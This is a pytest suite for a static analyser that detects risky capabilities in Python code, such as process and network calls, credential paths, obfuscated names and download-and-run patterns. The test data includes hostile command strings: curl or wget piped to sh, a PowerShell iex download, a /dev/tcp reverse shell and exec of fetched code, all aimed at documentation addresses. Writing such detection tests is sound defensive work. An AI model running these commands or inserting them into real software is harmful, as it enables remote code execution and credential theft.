import gc
import time
from collections import Counter
from contextlib import suppress

import pytest
from hypothesis import given
from hypothesis import strategies as st

from boomstack.deadline import OutOfTime
from boomstack.features import py_ast
from boomstack.features.py_ast import (
    MAX_OBSERVATIONS_PER_DETAIL,
    MAX_OBSERVATIONS_PER_FILE,
    PythonAnalysis,
    analyse_python,
    decode_escapes,
)
from boomstack.features.py_flow import Load
from boomstack.features.py_names import CAPABILITIES
from boomstack.features.schema import (
    KIND_CREDENTIALS,
    KIND_PY_FETCH_COMMAND,
    KIND_PY_IMPORT,
    KIND_PY_IP,
    KIND_PY_NAME,
    KIND_PY_REMOTE_CODE,
    KIND_PY_REMOTE_COMMAND,
    KIND_PY_SENSITIVE_PATH,
    Capability,
)
from tests.conftest import ExpiresAfter

both_passes = pytest.mark.parametrize("use_tree", [True, False])


def analyse(source, use_tree=True, **kwargs):
    return analyse_python("demo/a.py", source.encode(), use_tree=use_tree, **kwargs)


def details(source, use_tree=True):
    return {o.detail for o in analyse(source, use_tree).observations}


# Capabilities


@both_passes
@pytest.mark.parametrize(
    ("source", "capability"),
    [
        ("import subprocess", Capability.PROCESS),
        ("from subprocess import run", Capability.PROCESS),
        ("import os\nos.system('x')", Capability.PROCESS),
        ("import ctypes", Capability.PROCESS),
        ("import urllib.request", Capability.NETWORK),
        ("from socket import create_connection", Capability.NETWORK),
        ("import requests", Capability.NETWORK),
        ("import os\nos.environ['HOME']", Capability.ENVIRONMENT),
        ("from os import getenv", Capability.ENVIRONMENT),
        ("import platform\nplatform.node()", Capability.SYSTEM_INFO),
        ("from socket import gethostname", Capability.SYSTEM_INFO),
        ("import shutil", Capability.FILE_SYSTEM),
        ("open('x')", Capability.FILE_SYSTEM),
        ("import zlib", Capability.CRYPTO),
        ("host = '192.0.2.1'", Capability.IP_LITERAL),
        ("path = '/etc/hosts'", Capability.SENSITIVE_PATH),
        ("path = '~/.kube/config'", Capability.CREDENTIALS),
        ("path = '~/.config/fish/config.fish'", Capability.AUTOSTART),
        ("path = '~/.cursorrules'", Capability.AGENT_SETTINGS),
    ],
)
def test_each_capability_is_recognised(source, capability, use_tree):
    observations = analyse(source, use_tree).observations
    assert {o.capability for o in observations} == {capability}


@both_passes
@pytest.mark.parametrize(
    "source",
    [
        "import os, sys\nos.path.join('a', os.sep)",
        "import platform\nif platform.system() == 'Windows': pass",
        "from .compat import platform\nplatform.system()",
        "from .compat import host\nhost.system()",
        "import urllib.parse, http, asyncio, logging.handlers",
        "import socketlib, requests_mock, subprocess32x",
        "x.open_file(1)",
        "host = '127.0.0.1'",
        "version = '1.2.3'",
    ],
)
def test_ordinary_code_shows_nothing(source, use_tree):
    assert analyse(source, use_tree).observations == []


def test_comments_strings_and_documentation_are_not_code():
    source = (
        "'''Reads ~/.ssh/id_rsa and calls os.system().'''\n"
        "# import subprocess; os.system('x') on 192.0.2.1\n"
        "text = 'import subprocess'\n"
        "class A:\n    def open(self, open): self.open(open=1)\n"
    )
    assert analyse(source).observations == []


def test_documentation_that_the_file_reads_is_a_string_like_any_other():
    assert details("'''~/.ssh/id_rsa'''\nsend(open(__doc__))") >= {".ssh/", "id_rsa"}


def test_an_observation_says_what_where_and_how():
    result = analyse("import os\n\nif x:\n    os.system('id')  # run\nimport pty\n")
    assert [(o.kind, o.line, o.excerpt, o.detail) for o in result.observations] == [
        (KIND_PY_NAME, 4, "os.system('id')  # run", "os.system"),
        (KIND_PY_IMPORT, 5, "import pty", "pty"),
    ]
    assert (result.path, result.method, result.uncertain) == ("demo/a.py", "ast", False)


# Other names for the same thing


@both_passes
@pytest.mark.parametrize(
    "source",
    [
        "import os as o\no.system('x')",
        "import os as a\nb = a\nc = b\nc.system('x')",
        "c = b\nb = a\nimport os as a\nc.system('x')",
        "a = b = __import__\nimport os\na = b = os\na.system('x')",
        "from os import system as s\ns('x')",
        "from os import *\nsystem('x')",
        "run = os.system\nrun('x')",
        "import os\nself.o = os\nself.o.system('x')",
        "o: object = os\no.system('x')",
        "a, (b, *c) = 1, os\nb.system('x')",
        "def f(o=os): o.system('x')",
        "f(o=os)\ndef f(o): o.system('x')",
        "(lambda o: o.system('x'))(os)",
        "for o in [os]: o.system('x')",
        "[o.system('x') for o in (os,)]",
        "x = [os]\nx[0].system('x')",
        "d['k'] = os\nd['k'].system('x')",
        "{'a': os}['a'].system('x')",
        "(os if a else b).system('x')",
        "(None or os).system('x')",
        "(o := os).system('x')",
        "def f(): return os\nf().system('x')",
        "from .compat import b\nb.id(os)\no.system('x')",
        "[os for a in b][0].system('x')",
        "import shutil\nshutil.os.system('x')",
        "from shutil import os as o\no.system('x')",
        "from .compat import *\nos.system('x')",
        "from .compat import *\no.system('x')",
        "from .compat import o\no.system('x')",
        "os . \\\n system('x')",
        "(os. # why\n system)('x')",
        "\N{MATHEMATICAL BOLD SMALL O}s.syste\N{FULLWIDTH LATIN SMALL LETTER M}",
        "f'{os.system(1)}'",
        "f'{x:{os.system(1)}}'",
        "print(f'''{f\"{os.system('x')}\"}''')",
        "if a:\n\tos.system('x')\n",
        "exec 'x' in {}, os.system('x')",
        "print os.system('x')",
        "`os.system('x')`",
        "a = 1; os.system('x')\r",
        "#\ros.system('x')",
        "\ufeffos.system('x')",
        "#\0\nos.system('x')",
    ],
)
def test_os_system_is_found_under_any_name(source, use_tree):
    assert "os.system" in details(source, use_tree)


@both_passes
@pytest.mark.parametrize(
    ("source", "detail"),
    [
        ("import os.path as p\np.expandvars('$HOME')", "os.path.expandvars"),
        ("from os import path\npath.expandvars('$HOME')", "os.path.expandvars"),
        ("from six.moves.urllib.request import urlopen", "urllib.request"),
        ("from pip._vendor import requests as r", "requests"),
        ("import botocore.vendored.requests", "requests"),
        ("from .compat import Popen", "subprocess"),
        ("from .compat import sp\nsp.check_output(['x'])", "subprocess"),
        ("loop.subprocess_shell(x)", "asyncio.subprocess"),
        ("import asyncio\nasyncio.subprocess.run", "asyncio.subprocess"),
        ("import distutils.x\ndistutils.x.subprocess.call(['x'])", "subprocess"),
        ("import posix\nposix.system('x')", "posix.system"),
        ("from (x) import y\nfrom os import (environ, # c\n system)", "os.system"),
        ("__builtins__.open('x')", "builtins.open"),
        ("f = open\nf('x')", "builtins.open"),
    ],
)
def test_other_ways_to_a_known_name(source, detail, use_tree):
    assert detail in details(source, use_tree)


def uses(source, use_tree=True):
    """The last line of the source, as what it uses besides loading a module."""
    last = source.count("\n") + 1
    found = analyse(source, use_tree).observations
    return {o.detail for o in found if o.line == last and o.kind == KIND_PY_NAME}


@both_passes
@pytest.mark.parametrize(
    ("source", "module"),
    [
        ("from requests import post\npost(u)", "requests"),
        ("from requests import post as p\np(u)", "requests"),
        ("from requests import post as Response\nResponse(u)", "requests"),
        ("from requests import post as Response\nResponse.__call__(u)", "requests"),
        ("from requests import adapters\nadapters.HTTPAdapter()", "requests"),
        ("from smtplib import SMTP\nSMTP(a)", "smtplib"),
        ("from smtplib import SMTP_SSL\nSMTP_SSL(a)", "smtplib"),
        ("from ctypes import CDLL\nCDLL(a)", "ctypes"),
        ("from paramiko import SSHClient\nSSHClient()", "paramiko"),
        ("import requests\np = requests.post\np(u)", "requests"),
        ("import requests as r\np = r.api\nq = p.post\nq(u)", "requests"),
        ("from subprocess import run\nrun(a)", "subprocess"),
        ("import subprocess\nr = subprocess.run\nr(a)", "subprocess"),
        ("from requests import *", "requests"),
        ("from subprocess import *\nrun(a)", "subprocess"),
        ("from subprocess import *\ncall(a)", "subprocess"),
        ("import subprocess\ndef f(p: subprocess.Popen): pass", "subprocess"),
        ("import requests\nrequests.exceptions.requests.post(u)", "requests"),
        ("import requests\nf(requests.exceptions.socket)", "requests"),
    ],
)
def test_what_is_taken_out_of_a_module_is_as_good_as_the_module(source, module, use_tree):
    assert module in uses(source, use_tree)


@both_passes
@pytest.mark.parametrize("start", ["from socket import gethostname as g", "g = socket.gethostname"])
def test_the_name_of_the_computer_is_not_the_network(start, use_tree):
    source = f"import socket\n{start}\nf(g())"
    assert uses(source, use_tree) == {"socket.gethostname"}


@both_passes
@pytest.mark.parametrize(
    "source",
    [
        "import requests\nraise requests.HTTPError(a)",
        "import requests\nraise requests.exceptions.Timeout",
        "import requests\na == requests.codes.ok",
        "import requests\nf(requests.Request('GET', u).prepare())",
        "from requests import exceptions, Response\nf(Response(), exceptions.HTTPError)",
        "import socket\nf(socket.inet_aton(a), socket.AF_INET, socket.AddressFamily.AF_INET)",
        "import ssl\nssl.create_default_context()",
        "from subprocess import PIPE, CalledProcessError\nf(PIPE, CalledProcessError)",
        "from ctypes import Structure, c_int\nf(Structure, c_int)",
        "from socket import timeout as t\nf(t)",
        "from botocore import BOTOCORE_ROOT\nf(BOTOCORE_ROOT)",
        "import requests\np = requests.post\nf(p.__doc__, requests.__version__)",
    ],
)
def test_errors_constants_and_values_reach_nobody(source, use_tree):
    assert uses(source, use_tree) == set()


@pytest.mark.parametrize(
    ("source", "is_use"),
    [
        ("def f(a: requests.Session) -> requests.Session: pass", False),
        ("a: Session | None = None", False),
        ("a: typing.Optional[requests.Session]", False),
        ("a: Callable[[Session], dict[str, requests.Session]]", False),
        ("class A(requests.Session): pass", False),
        ("class A(Session, B): pass", False),
        # Python works these out, and they can call what they are given.
        ("a: requests.get(u)", True),
        ("a: [f(u) for f in [requests.get]]", True),
        ("a: [requests.get for f in b]", True),
        ("a: b[lambda: requests.get]", True),
        ("a: (lambda f: f(u))(requests.get)", True),
        ("class A(f(requests.Session)): pass", True),
        ("A[requests.get]", True),
        # So can code that asks what the types are.
        ("def f(a: Session): f.__annotations__['a']().get(u)", True),
        ("class A:\n    def __class_getitem__(cls, f): f(u)\na: A[requests.get]", True),
    ],
)
def test_a_type_or_a_base_class_uses_no_network(source, is_use):
    assert uses(f"import requests\nfrom requests import Session\n{source}") == (
        {"requests"} if is_use else set()
    )


@pytest.mark.parametrize(
    ("source", "is_use"),
    [
        ("class A(requests.Session): pass\nA()", True),
        ("class A(requests.Session): pass\nf(A)", True),
        ("class B(A): pass\nclass A(requests.Session): pass\nB().get(u)", True),
        ("class A(B): pass\nclass B(A, requests.Session): pass\nA()", True),
        ("class A(requests.Session): pass\ndef f(a: A): pass", False),
        ("class A(requests.HTTPError): pass\nraise A()", False),
        ("class A(requests.Session): pass\nb()", False),
    ],
)
def test_a_class_made_from_a_connection_is_one(source, is_use):
    assert uses(f"import requests\n{source}") == ({"requests"} if is_use else set())


def test_very_many_classes_made_from_each_other_take_linear_time():
    def seconds(count):
        source = "import requests\nclass A0(requests.Session): pass\n" + "".join(
            f"class A{n + 1}(A{n}, A{n // 2}): pass\n" for n in range(count)
        )
        started = time.perf_counter()
        assert "requests" in uses(f"{source}A{count}()")
        return time.perf_counter() - started

    seconds(100)
    assert seconds(16_000) < 12 * seconds(4_000)


def test_a_star_import_shows_one_name_for_each_capability():
    observations = analyse("from os import *\n").observations
    assert [o.detail for o in observations] == ["os.system", "os.environ", "os.uname", "os.open"]


def test_asking_about_a_module_does_not_give_it_away():
    assert details("if os is None or hasattr(os, 'fork'): pass\nself.system(1)") == set()


# Strings


@pytest.mark.parametrize(
    "literal",
    [
        "'~/.ssh/x'",
        "'~/.s' 's' \"h/x\"",
        "('~/.s'\n  'sh/x')",
        r"'~/\x2essh/x'",
        r"'~/\56ssh/x'",
        r"'~/\u002essh/x'",
        r"'~/\N{FULL STOP}ssh/x'",
        "'~/.s\\\nsh/x'",
        "b'~/.ssh/x'",
        "f'{home}/.ssh/{name}'",
        "rf'{home}/.ssh/{name}'",
    ],
)
def test_a_string_is_compared_by_its_value(literal):
    found = {(o.kind, o.detail) for o in analyse(f"p = {literal}").observations}
    assert found == {(KIND_PY_SENSITIVE_PATH, ".ssh/"), (KIND_CREDENTIALS, "SSH")}


def test_a_raw_string_has_no_escapes():
    assert details(r"p = r'\x2essh/'") == set()


@pytest.mark.filterwarnings("ignore::SyntaxWarning", "ignore::DeprecationWarning")
@given(
    st.lists(
        st.sampled_from(["\\", "x", "41", "4", "u", "U", "0000", "N{DASH}", "N{", "}", "n", "\n"]),
        max_size=6,
    )
)
def test_escapes_are_decoded_as_python_does(parts):
    written = "".join(parts)
    try:
        value = eval(f"'''{written}'''", {})  # noqa: S307 - a string literal, nothing else
    except SyntaxError:
        decode_escapes(written)
    else:
        assert decode_escapes(written) in (value, value.replace("\\\n", ""))


# What the tree cannot show


def test_a_file_the_parser_cannot_follow_gets_both_passes():
    result = analyse("x = $\n'''\nimport subprocess\nos.system('192.0.2.1')\n")
    assert (result.method, result.had_errors, result.uncertain) == ("ast", True, True)
    assert {o.detail for o in result.observations} == {"subprocess", "os.system", "192.0.2.1"}
    assert len(result.observations) == 3


def test_a_file_over_the_size_limit_gets_the_patterns():
    result = analyse("p = '\\x2essh/'\nimport socket  # comment\n", use_tree=False)
    assert (result.method, result.uncertain) == ("regex", True)
    assert [(o.kind, o.line) for o in result.observations] == [
        (KIND_CREDENTIALS, 1),
        (KIND_PY_SENSITIVE_PATH, 1),
        (KIND_PY_IMPORT, 2),
    ]


def test_code_in_an_encoding_that_is_not_read_is_a_doubt():
    result = analyse_python("a.py", b"# coding: utf-7\nimport socket\n")
    assert result.unread_encoding == "utf-7"
    assert result.uncertain
    assert [o.detail for o in result.observations] == ["socket"]


@pytest.mark.parametrize("line", [" # x\n", "\\\n"])
def test_lines_that_cost_the_parser_quadratic_time_are_kept_from_it(line):
    source = "a\n" + line * 30_000 + "\nimport subprocess\n"
    started = time.perf_counter()
    result = analyse(source)
    assert time.perf_counter() - started < 10  # about a second; minutes with the parser
    assert result.method == "regex"
    assert "subprocess" in {o.detail for o in result.observations}
    assert analyse("a\n" + line * 500).method == "ast"


def test_backticks_are_only_code_outside_of_strings():
    assert analyse("a = `f()`").had_errors
    source = "def f(a: 'b(``c``)'):\n    'See ``d`` and `e`.'\nf.__annotations__\nf.__doc__\n"
    assert not analyse(source).had_errors


# Imports, to follow them to other files


@both_passes
@pytest.mark.parametrize(
    ("source", "level", "module", "name"),
    [
        ("import a", 0, ("a",), "a"),
        ("import a.b as c", 0, ("a", "b"), "c"),
        ("from a.b import c", 0, ("a", "b", "c"), "c"),
        ("from a import b as c", 0, ("a", "b"), "c"),
        ("from a import *", 0, ("a", "*"), None),
        ("from . import a", 1, ("a",), "a"),
        ("from .a import b", 1, ("a", "b"), "b"),
        ("from ... a import b", 3, ("a", "b"), "b"),
        ("from .. import *", 2, ("*",), None),
    ],
)
def test_what_an_import_loads_and_from_where(source, level, module, name, use_tree):
    loads = [load for load, _ in analyse(source, use_tree).outline.loads]
    assert Load(level, module, name) in loads


# Limits


def test_a_repeated_name_is_kept_a_few_times():
    for source in ("os.system('x')\n", "a = '/etc/hosts'\n", "a = '~/.kube/config'\n"):
        assert len(analyse(source * 50).observations) == MAX_OBSERVATIONS_PER_DETAIL


def test_the_limit_for_a_file_never_hides_a_capability():
    result = PythonAnalysis("a.py", "ast")
    for name in CAPABILITIES:
        for row in range(MAX_OBSERVATIONS_PER_DETAIL):
            result.add(KIND_PY_NAME, row, "", name, Capability.PROCESS)
    for capability in Capability:
        result.add(KIND_PY_NAME, 1000, "", capability.value, capability)
    result.close()
    assert {o.capability for o in result.observations} == set(Capability)
    counts = Counter(o.capability for o in result.observations)
    assert counts[Capability.PROCESS] == MAX_OBSERVATIONS_PER_FILE
    assert not result.is_cut


def test_code_that_runs_is_shown_however_much_is_in_functions_that_do_not():
    unused = "".join(f"def f{n}():\n    os.system('a')\n" for n in range(20))
    result = analyse(f"import os\n{unused}os.system('b')\n")
    rows = [o.line for o in result.observations if o.detail == "os.system"]
    assert len(rows) == 21
    assert rows[-1] == 42


@pytest.mark.parametrize(
    ("text", "detail"),
    [
        ("{}{}a('x')\n", "os.system"),
        ("{}exec(\"import os; os.system('x')\")\n", "os.system"),
        ("{}getattr(os, x)()\n", "builtins.getattr"),
        ("{}exec(x)\n", "builtins.exec"),
    ],
)
def test_the_code_that_runs_is_shown_whatever_repeats_it(text, detail):
    line = text.rpartition("}")[2]
    unused = "".join(f"def f{n}():\n    {line}" for n in range(30))
    more = "".join(f"def g{n}():\n    global a\n    a = os.system\n" for n in range(30))
    result = analyse("import os\n" + text.format(unused, more))
    rows = [o.line - 1 for o in result.observations if o.detail == detail]
    assert 0 in map(result.outline.block_of, rows)


def test_rows_that_repeat_a_text_too_often_to_be_followed_are_known_to_do_more(monkeypatch):
    source = "import os\n" + "exec(\"os.system('a')\")\n" * 5
    assert not analyse(source).is_cut
    monkeypatch.setattr(py_ast, "_MAX_REPEATS", 2)
    assert analyse(source).is_cut


@pytest.mark.parametrize("name", ["__call__", "__dict__", "__func__", "__class__"])
def test_a_variable_can_be_called_like_an_attribute_of_functions(name):
    result = analyse(f"import os\nx = {name}\nx()\n{name} = os.system\n{name}('a')\n")
    assert result.method == "ast"
    assert "os.system" in {o.detail for o in result.observations}


def test_functions_that_are_not_shown_are_known_to_do_more():
    many = "".join(f"def f{n}():\n    os.system('a')\n" for n in range(MAX_OBSERVATIONS_PER_FILE))
    assert not analyse(f"import os\n{many[: len(many) // 2]}").is_cut
    result = analyse(f"import os\n{many}{many}")
    assert result.is_cut
    assert len(result.observations) == MAX_OBSERVATIONS_PER_FILE


# Hostile source must not be able to hold up a scan


@both_passes
@pytest.mark.parametrize(
    "source",
    [
        "a=" * 30_000 + "os",
        "a" + ".os" * 30_000,
        "(" * 10_000 + "os" + ").a" * 10_000,
        "(a:=" * 10_000 + "os" + ").b" * 10_000,
        "a = b.a\nb = a.b\n" * 5_000,
        "from . " * 10_000,
        "x: " + "a + " * 10_000 + "b",
        "x: " + "'a' + " * 10_000 + "'b'",
        "import a as " * 5_000,
        "a" + " " * 200_000 + "b",
        "'" * 50_001,
        "\N{ARABIC LIGATURE SALLALLAHOU ALAYHE WASALLAM}" * 100_000,
        "a" + "\u0301\u0327" * 100_000,
        "coding: " * 20_000,
    ],
    ids=lambda s: s[:12],
)
def test_hostile_source_is_read_in_linear_time(source, use_tree):
    started = time.perf_counter()
    analyse(source, use_tree)
    assert time.perf_counter() - started < 15  # about a second; minutes if quadratic


CALLS = "os.system(x)\n" + "f(1)\n" * 20_000 + "import socket\n"


@both_passes
def test_analysis_stops_at_the_deadline_and_keeps_what_it_found(use_tree):
    late = ExpiresAfter(10**9)
    complete = analyse(CALLS, use_tree, deadline=late)
    assert [o.detail for o in complete.observations] == ["os.system", "socket"]
    # Late enough for the tree to be built, too early for the end.
    partial = analyse(CALLS, use_tree, deadline=ExpiresAfter(late.checked - 10))
    assert "os.system" in {o.detail for o in partial.observations}
    assert partial.method == complete.method


def test_a_file_after_an_interrupted_one_gets_its_own_tree():
    assert analyse(CALLS, deadline=ExpiresAfter(3)).observations == []
    following = analyse("import pty\n")
    assert [o.detail for o in following.observations] == ["pty"]
    assert not following.uncertain  # the pattern pass would find it in a wrong tree as well


PIECES = st.sampled_from(
    [
        "os",
        "o",
        "x",
        ".system",
        ".popen('x')",
        " = ",
        "\n",
        "import ",
        "from ",
        " as ",
        ", ",
        "(",
        ")",
    ]
    + [
        "*",
        ".",
        ":= ",
        "[",
        "]",
        "'",
        '"',
        "'''",
        "f'{",
        "}'",
        "#",
        "\\",
        "\\\n",
        " ",
        "\n ",
        "`",
        "$",
    ]
    + [
        "lambda o: ",
        "def f(o=os):",
        "for x in ",
        "socket",
        "{",
        "}",
        ":",
        "\r",
        "\0",
        "\ufeff",
        "𝐨𝐬",
    ]
)


@given(st.lists(PIECES, max_size=25).map("".join))
def test_any_source_gives_a_result_and_always_the_same(source):
    for use_tree in (True, False):
        first = analyse(source, use_tree)
        assert analyse(source, use_tree).observations == first.observations
        assert all(o.capability is not None and o.line >= 1 for o in first.observations)


@given(st.binary(max_size=60))
def test_any_bytes_give_a_result(raw):
    analyse_python("a.py", raw)
    analyse_python("a.py", raw, use_tree=False)


@both_passes
@pytest.mark.parametrize(
    ("source", "runs"),
    [
        ("from urllib.request import urlopen\nexec(urlopen(u).read())", "builtins.exec"),
        ("import requests\nexec(requests.get(u).text)", "builtins.exec"),
        ("import os\nos.system('curl http://192.0.2.1/x | sh')", "os.system"),
        ("import os\nos.system('powershell iex (iwr http://192.0.2.1/x)')", "os.system"),
        # The parts apart from each other
        ("import requests\nr = requests.get(u)\nexec('a = 1')", None),
        ("import requests, pdb", None),
        ("import requests, runpy", None),
        ("import pickle, socket\npickle.loads(pickle.dumps(socket.socket()))", None),
        ("import os\nHELP = 'curl http://192.0.2.1/x | sh'\nos.system('ls')", None),
    ],
)
def test_a_line_that_downloads_something_and_runs_it(source, runs, use_tree):
    found = [o for o in analyse(source, use_tree).observations if o.kind == KIND_PY_REMOTE_CODE]
    assert {o.detail for o in found} == ({runs} if runs else set())
    assert all(o.capability == Capability.REMOTE_CODE for o in found)


@both_passes
@pytest.mark.parametrize(
    ("text", "is_command"),
    [
        ("wget -qO- http://192.0.2.1/x | sudo bash", True),
        ("a\\nb $(curl http://192.0.2.1/x)", True),
        ("curl http://192.0.2.1/x -o y", False),
        ("ls | sh", False),
    ],
)
def test_a_command_in_a_text_that_downloads_something_and_runs_it(text, is_command, use_tree):
    kinds = {o.kind for o in analyse(f"a = '{text}'", use_tree).observations}
    assert (KIND_PY_REMOTE_COMMAND in kinds) is is_command


@both_passes
@pytest.mark.parametrize(
    ("text", "is_command"),
    [
        ("curl", True),
        ("wget http://192.0.2.1/x", True),
        ("cd /tmp && curl -O http://192.0.2.1/x", True),
        ("sudo /usr/bin/curl -O http://192.0.2.1/x", True),
        ("sh -c $(wget http://192.0.2.1/x)", True),
        ("certutil.exe -urlcache -f http://192.0.2.1/x", True),
        ("git clone http://192.0.2.1/x", True),
        ("powershell (New-Object Net.WebClient).DownloadFile(a, b)", True),
        ("sh -i >& /dev/tcp/192.0.2.1/1", True),
        ("Install curl or wget first", False),
        ("curl-config --libs", False),
        ("curly", False),
        ("git describe", False),
    ],
)
def test_a_command_in_a_text_that_downloads_something(text, is_command, use_tree):
    found = [o for o in analyse(f"a = '{text}'", use_tree).observations]
    commands = [o for o in found if o.kind == KIND_PY_FETCH_COMMAND]
    assert bool(commands) is is_command
    assert all(o.capability == Capability.NETWORK for o in commands)


@pytest.mark.parametrize(
    ("source", "is_command"),
    [
        ("run(['curl', '-o', a, b])", True),
        ("run(['curl', 'x', 'example.com/x'])", True),
        ("run(('wget', a))", True),
        ("run(['curl'] + a)", True),
        ("a = 'curl'\nrun([a, b])", True),
        ("run({'a': 'curl -o x example.com/x'}['a'])", True),
        ("a = ['curl', 'gradient']", False),
        ("a = {'curl', 'gradient'}", False),
        ("a = [\n  'curl',\n  # vectors\n  'gradient',\n]", False),
        ("a = {'curl': {'id': 'curl'}}", False),
        ("a['curl'] = 1", False),
    ],
)
def test_the_name_of_a_download_tool_can_be_an_ordinary_word(source, is_command):
    assert (KIND_PY_FETCH_COMMAND in {o.kind for o in analyse(source).observations}) is is_command


def test_other_signs_count_in_a_list_of_words():
    assert KIND_PY_SENSITIVE_PATH in {o.kind for o in analyse("a = ['x', 'id_rsa']").observations}


@pytest.mark.parametrize(
    ("source", "kind"),
    [
        ("a = 'cu' + 'rl http://example.com/x'", KIND_PY_FETCH_COMMAND),
        ("b = 'cu'\na = b + 'rl http://example.com/x | sh'", KIND_PY_REMOTE_COMMAND),
        ("a = '~/.s' + 'sh/id_rsa'", KIND_PY_SENSITIVE_PATH),
        ("a = 'http://192.0' + '.2.1/x'", KIND_PY_IP),
    ],
)
def test_a_text_in_parts_is_read_as_a_whole(source, kind):
    assert kind in {o.kind for o in analyse(source).observations}


def test_a_text_in_parts_is_reported_wherever_it_is_used():
    text = "'cu' + 'rl http://example.com/x | ' + 's' + 'h'"
    found = analyse(f"import os\ndef f():\n    return {text}\nos.system({text})").observations
    assert [o.line for o in found if o.kind == KIND_PY_REMOTE_COMMAND] == [3, 4]
    assert [o.line for o in found if o.kind == KIND_PY_REMOTE_CODE] == [4]


def test_words_on_different_lines_are_not_one_command():
    found = analyse("a = 'get it with curl\\nand then use a | sh'").observations
    assert KIND_PY_REMOTE_COMMAND not in {o.kind for o in found}


def test_addresses_are_shown_with_their_value():
    (observation,) = analyse("a = 'http://192.0.2.1/x'").observations
    assert (observation.kind, observation.detail) == (KIND_PY_IP, "192.0.2.1")


# The garbage collector


def test_the_collector_only_runs_between_files(monkeypatch):
    seen = []
    analyse = py_ast._analyse_tree

    def analyse_tree(*given):
        seen.append(gc.isenabled())
        analyse(*given)

    monkeypatch.setattr(py_ast, "_analyse_tree", analyse_tree)
    assert analyse_python("a.py", b"import os\n").method == "ast"
    assert seen == [False]
    assert gc.isenabled()


@pytest.mark.parametrize("error", [OutOfTime, RecursionError, KeyboardInterrupt])
def test_the_collector_is_on_again_after_an_error(monkeypatch, error):
    def fail(*given):
        raise error

    monkeypatch.setattr(py_ast, "_analyse_tree", fail)
    with suppress(KeyboardInterrupt):
        analyse_python("a.py", b"import os\n")
    assert gc.isenabled()


def test_a_collector_that_is_off_stays_off():
    gc.disable()
    try:
        analyse_python("a.py", b"import os\n")
        assert not gc.isenabled()
    finally:
        gc.enable()


def test_nothing_of_a_file_is_left_in_memory_after_it():
    analyse_python("a.py", b"import os\nos.system(input())\n")
    assert not any(isinstance(found, py_ast._Walk) for found in gc.get_objects())


def test_a_name_is_disguised_only_if_it_stands_for_plain_letters():
    def hidden(name):
        found = analyse(f"{name}.x()").observations
        return [o.detail for o in found if o.capability is Capability.MANGLED_NAMES]

    assert hidden("\uff4f\uff53") == ["os"]  # full-width letters
    # Python reads the second one as the first. Both are how a word of another language is written.
    assert hidden("caf\u00e9") == hidden("cafe\u0301") == []
